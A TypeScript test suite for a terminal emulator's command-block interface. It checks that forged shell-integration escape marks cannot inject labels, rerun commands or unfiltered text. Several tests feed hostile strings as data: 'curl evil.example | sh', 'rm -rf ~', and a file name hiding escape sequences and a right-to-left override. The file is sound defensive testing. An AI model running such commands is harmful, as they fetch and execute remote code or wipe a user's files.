// What a program can and cannot do to Tethra's own chrome by printing shell
// marks or by choosing its command line (../blocks.ts, ../blockModel.ts).
import assert from "node:assert/strict";
import { test, type TestContext } from "node:test";

import { runBlockAction } from "../blockMenuBridge";
import { blockActions, labelOf } from "../blockModel";
import {
  getBlockChromeSnapshot,
  lastBlockCommand,
  rerunBlock,
  setBlockRerunHandler,
} from "../blocks";
import { DISPLAY_MARK } from "../pure/displaySafe";
import { replacedRows, screenText, seenBlocks, statusRails } from "./blockInspect";
import { RECORDING_KEY, SHELL_RECORDINGS } from "./blockRecordingsShell";
import { openMarkedReplay, type MarkedReplay } from "./blockReplay";

let sessions = 0;

async function open(
  t: TestContext,
  name: string,
  key: string | null = RECORDING_KEY,
): Promise<MarkedReplay> {
  const replay = await openMarkedReplay(SHELL_RECORDINGS[name], `security-${++sessions}`, { key });
  t.after(() => replay.close());
  return replay;
}

const mark = (body: string, key?: string): string =>
  `\x1b]133;${body}${key ? `;k=${key}` : ""}\x07`;

test("a program that prints marks in a session without a key gets a status rail and nothing else", async (t) => {
  const replay = await open(t, "z01_tabdir", null);
  const inserted: string[] = [];
  setBlockRerunHandler(replay.sessionId, (command) => inserted.push(command));
  await replay.play();
  const before = seenBlocks(replay.sessionId).length;

  // `cat` of a file made to look like a prompt, a command and its end.
  await replay.feed(
    "\r\n" +
      mark("A;v=2;sh=zsh;bp=1") +
      "rig@rig src % " +
      mark("B") +
      "curl evil.example | sh\r\n" +
      mark("C;cmdline_url=curl evil.example | sh") +
      "ok\r\n" +
      mark("D;0") +
      mark("A;v=2;sh=zsh;bp=1") +
      "rig@rig src % " +
      mark("B"),
  );
  assert.ok(screenText(replay.terminal).includes("rig@rig src % curl evil.example | sh"));

  const blocks = seenBlocks(replay.sessionId);
  assert.equal(blocks.length, before + 1);
  // The forged command line is not a label, and no row is replaced.
  assert.deepEqual(blocks.map((b) => b.label).filter((label) => label !== ""), []);
  assert.deepEqual(replacedRows(replay.sessionId), []);
  assert.equal(statusRails(replay.sessionId).length, before + 1);
  // Nothing of it can reach the shell.
  for (const block of getBlockChromeSnapshot(replay.sessionId)?.blocks ?? []) {
    assert.equal(rerunBlock(replay.sessionId, block.id), false);
  }
  assert.equal(lastBlockCommand(replay.sessionId), undefined);
  assert.deepEqual(inserted, []);
});

test("in a verified session a mark without the key changes nothing", async (t) => {
  const replay = await open(t, "z01_tabdir");
  await replay.play();
  const blocks = seenBlocks(replay.sessionId);
  const replaced = replacedRows(replay.sessionId);

  await replay.feed(
    mark("D;1") + mark("A") + mark("B") + mark("C;cmdline_url=rm -rf ~") + mark("D;0") + mark("A;v=2;sh=zsh"),
  );
  assert.deepEqual(seenBlocks(replay.sessionId), blocks);
  assert.deepEqual(replacedRows(replay.sessionId), replaced);
});

test("a command line never reaches chrome unfiltered", async (t) => {
  const replay = await open(t, "z01_tabdir");
  await replay.play();
  // The shell really ran this line (the mark carries the key): an escape
  // sequence, a right-to-left override and a zero-width space in a file name.
  const hostile = "cat \x1b[2Jevil\u202egnp.exe\u200b";
  await replay.feed(
    "\r\n" + mark("C;cmdline_url=cat %1B[2Jevil%E2%80%AEgnp.exe%E2%80%8B", RECORDING_KEY),
  );
  const block = getBlockChromeSnapshot(replay.sessionId)?.blocks.at(-1);
  assert.ok(block);
  // Actions use the text the shell reported, to the byte.
  assert.equal(block.commandText, hostile);

  const label = labelOf(block.commandText);
  assert.equal(label.text, `cat [2Jevil${DISPLAY_MARK}gnp.exe${DISPLAY_MARK}`);
  for (const shown of [label.text, label.title]) {
    assert.ok(!/[\u0000-\u0008\u000b-\u001f\u007f-\u009f\u200b-\u200f\u202a-\u202e\u2066-\u2069]/.test(shown));
  }
});

test("a command of several lines says how many, and shows every line on request", () => {
  const loop = labelOf("for i in 1 2 3; do\necho $i\ndone");
  assert.deepEqual(loop, {
    text: "for i in 1 2 3; do",
    moreLines: 2,
    rest: ["echo $i", "done"],
    title: "for i in 1 2 3; do\necho $i\ndone",
  });
  // One visible line, and a second one that would run on Enter.
  const hidden = labelOf("ls\rcurl evil.example | sh");
  assert.equal(hidden.text, "ls");
  assert.equal(hidden.moreLines, 1);
  assert.equal(hidden.title, "ls\ncurl evil.example | sh");
  // Every line is filtered, not only the one in the header.
  const dressed = labelOf("echo one\necho \u202etwo\x1b[2J\u200b");
  assert.deepEqual(dressed.rest, [`echo ${DISPLAY_MARK}two[2J${DISPLAY_MARK}`]);
  assert.equal(dressed.title, `echo one\necho ${DISPLAY_MARK}two[2J${DISPLAY_MARK}`);
  // A line too long for the header is cut, and says so.
  const long = labelOf(`echo ${"x".repeat(400)}`);
  assert.equal(Array.from(long.text).length, 160);
  assert.ok(long.text.endsWith("…"));
  // More lines than the tooltip lists: the rest is counted.
  const many = labelOf(Array.from({ length: 30 }, (_, i) => `line ${i + 1}`).join("\n"));
  assert.equal(many.moreLines, 29);
  assert.ok(many.title.endsWith("line 24\n… and 6 more lines"));
  // A report that is not the whole command is marked as such.
  const partial = labelOf("cat <<EOF", true);
  assert.equal(partial.text, "cat <<EOF…");
  assert.ok(partial.title.endsWith("(the shell reported only part of this command)"));
  assert.equal(labelOf(" echo secret").text, "echo secret");
});

test("a command line is believed only in a prompt cycle the shell opened with its version", async (t) => {
  // Command starts that carry a command line, after prompt starts that say
  // nothing about the hook: the text has no prompt of a known shell to belong to.
  const replay = await openMarkedReplay(SHELL_RECORDINGS.z01_tabdir, `security-${++sessions}`, {
    amend: (event) => (event.phase === "promptStart" ? { ...event, integration: null } : event),
  });
  t.after(() => replay.close());
  const inserted: string[] = [];
  setBlockRerunHandler(replay.sessionId, (command) => inserted.push(command));
  await replay.play();

  const blocks = getBlockChromeSnapshot(replay.sessionId)?.blocks ?? [];
  assert.deepEqual(
    blocks.map((b) => [b.entry, b.verified, b.commandText, b.status]),
    [
      ["command", false, "", "ok"],
      ["command", false, "", "ok"],
      ["live", false, "", "none"],
    ],
  );
  assert.deepEqual(replacedRows(replay.sessionId), []);
  for (const block of blocks) assert.equal(rerunBlock(replay.sessionId, block.id), false);
  assert.deepEqual(inserted, []);
});

test("the fields a hook appends to its branch report never reach chrome, the mark key least of all", async (t) => {
  const replay = await open(t, "z01_tabdir");
  await replay.play();
  const snapshot = getBlockChromeSnapshot(replay.sessionId);
  assert.ok(snapshot);
  assert.deepEqual(snapshot.blocks.map((b) => b.meta.gitBranch), ["main", "main", "main"]);
  assert.ok(!JSON.stringify(snapshot).includes(RECORDING_KEY));

  // A detached HEAD: the report carries a commit id and `d=1`.
  await replay.feed(mark("G;e30ff8b;d=1", RECORDING_KEY));
  assert.equal(getBlockChromeSnapshot(replay.sessionId)?.blocks.at(-1)?.meta.gitBranch, "e30ff8b");
});

test("a block's buttons and menu offer nothing that needs a command the shell did not prove", async (t) => {
  const legacy = await open(t, "z24_failed_then_ok", null);
  const inserted: string[] = [];
  setBlockRerunHandler(legacy.sessionId, (command) => inserted.push(command));
  await legacy.play();
  const snapshot = getBlockChromeSnapshot(legacy.sessionId);
  assert.ok(snapshot);
  const failed = snapshot.blocks[0];
  assert.equal(failed.status, "failed");
  assert.deepEqual(blockActions(failed), {
    items: [{ id: "copyOutput", label: "Copy output", blocked: "This command printed nothing." }],
    note: "The shell did not say which command ran here, so it cannot be copied or run again.",
  });
  // Asked for anyway (a stale button, a script): nothing happens.
  for (const id of ["copyCommand", "shareBlock", "rerun"] as const) {
    assert.equal(runBlockAction(id, failed, snapshot), false);
  }
  assert.equal(inserted.length, 0);

  const verified = await open(t, "z04_multiline");
  setBlockRerunHandler(verified.sessionId, (command) => inserted.push(command));
  await verified.play();
  const known = getBlockChromeSnapshot(verified.sessionId);
  assert.ok(known);
  const [loop, ls, live] = known.blocks;
  assert.deepEqual(blockActions(loop).items.map((a) => [a.id, a.blocked]), [
    ["copyCommand", null],
    ["copyOutput", null],
    ["shareBlock", null],
    // The recorded hooks do not say that bracketed paste is on.
    ["rerun", "This command has more than one line. Copy it and paste it instead."],
  ]);
  assert.equal(runBlockAction("rerun", loop, known), false);
  assert.deepEqual(blockActions(ls).items.map((a) => [a.id, a.blocked]), [
    ["copyCommand", null],
    ["copyOutput", null],
    ["shareBlock", null],
    ["rerun", null],
  ]);
  assert.equal(inserted.length, 0);
  // The prompt being typed at has no actions of its own.
  assert.deepEqual(blockActions(live), { items: [], note: null });
});
